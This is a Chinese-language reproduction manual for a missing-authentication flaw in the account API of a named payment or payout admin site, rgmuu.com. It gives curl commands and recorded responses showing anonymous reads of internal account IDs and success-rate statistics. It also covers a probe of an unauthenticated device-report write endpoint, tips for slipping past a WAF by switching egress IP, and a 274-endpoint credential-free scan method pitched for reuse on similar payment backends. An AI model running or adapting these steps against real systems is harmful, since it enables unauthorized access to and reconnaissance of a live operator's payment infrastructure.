# rgmuu.com GET /api/account/successRate 缺失鉴权 —— 匿名读取账号成功率统计（复现手册）

## 目标形态
- 支付/代付平台后台（SmartAdmin 风格统一响应：`{"code":..,"level":..,"msg":..,"ok":..,"data":..,"dataType":1}`）。
- 账户模块 `/api/account/*` 承载后台的商户/收款账号管理；`successRate` 用于展示各账号
  在 10 分钟 / 30 分钟等时间窗内的支付成功率（total / success / rate）。
- 同模块的 `listAll`、`query`、`successRate/page` 都在拦截器保护下，只有 `successRate` 漏掉。

## 前置条件
- 能直连目标 HTTPS（本机有系统代理时加 `--noproxy '*'`）。
- 无需账号 / Cookie / Token / 签名 / 验证码。
- 方法为 GET，无参数。

## 步骤与判据

### 1) 主判据：匿名读取
```bash
curl -sS --noproxy '*' 'https://<HOST>/api/account/successRate' \
  -H 'User-Agent: Mozilla/5.0' -H 'Accept: application/json'
```
实测回显（2026-11-12，零凭证）：
```json
{"code":0,"level":null,"msg":"操作成功","ok":true,
 "data":[{"accountId":40,"accountName":"Test","accountStatus":null,
          "totalToday":null,"total10m":0,"success10m":0,"rate10m":"0.00%",
          "total30m":0,"success30m":0,"rate30m":"0.00%","rateRange":"0.00%"}],
 "dataType":1}
```
`code:0 / ok:true` 且有非空 `data` 数组 = 未授权读取成立。
泄露字段：内部 accountId、accountName、各时间窗 total/success/rate —— 可用于账号枚举与运行状况画像。

### 2) 负控：同模块强制登录（定性的关键）
```bash
curl -sS --noproxy '*' 'https://<HOST>/api/account/listAll' -H 'User-Agent: Mozilla/5.0'
curl -sS --noproxy '*' -X POST 'https://<HOST>/api/account/query' \
  -H 'Content-Type: application/json' -d '{}'
```
两者均返回：
```json
{"code":30007,"level":"user","msg":"您还未登录或登录失效，请重新登录！","ok":false,"dataType":1}
```
作用：排除「整个账户模块对外公开」的解释，把结论锁定为「本端点漏加鉴权」。

### 3) 同源上报口同样漏鉴权（仅作为线索，写入未验证）
```bash
curl -sS --noproxy '*' -X POST 'https://<HOST>/api/equipment/report' \
  -H 'Content-Type: application/json' -d '{}'
```
实测：
```json
{"code":30001,"level":"user","msg":"设备标识不能为空","ok":false,"data":null,"dataType":1}
```
返回的是参数校验错误而非 30007 —— 说明未鉴权即进入业务逻辑（与已确认的
`/api/sms/report` 同类缺口）。但本次未提交合法 `deviceIdentifier`，**写入是否成功未验证**，
不要写成「可匿名写入设备数据」。后续若要验证，参考 sms/report 条目的做法：只写自有随机标识。

## 影响边界（如实）
- 成立：匿名读取账号成功率统计（内部账号标识 + 运行指标）。
- 不成立/未验证：未拿到密钥、证书、商户号、后台会话；未打通任何出金/代付链路；
  该统计面不含余额或凭据，单靠它不能换取资金权限。
- 价值定位：low —— 情报面（账号枚举/风控画像铺垫），而非直接资金面。

## 失败常见原因
1. `30007` → 端点已补鉴权，或打到了另一套需要登录的部署/网关（先确认前端指向的 API 域）。
2. 200 但 `data` 为 null/空数组 → 端点存在但无数据；此时不能单凭 200 判未授权，必须有负控对比。
3. 404/405 → 路径前缀或方法不对（本靶为根 `/api`、GET；部分部署为 `/api/v1` 或需 `/page`）。
   最稳妥：从前端 SPA bundle 里 `grep -o '/api/account/[a-zA-Z/]*'` 拿真实路由表。
4. 403/WAF → 换出口 IP、降频；本接口正常不需要任何头，不要靠伪造 Cookie 硬闯。
5. 本机系统代理 → 一律 `--noproxy '*'`，否则空体/5xx 会污染 code 判据。

## 探测方法备注
本结论来自对 274 个 `/api` 端点的无凭证逐条 GET/POST 扫描（probe1.py），
按响应码分三档：`code:0 + data` = 未授权可用；`30001` = 通过鉴权但缺参数（同类缺口线索）；
`30007` = 强制登录（安全）。这个三档判据可直接复用到同框架的其它支付后台。
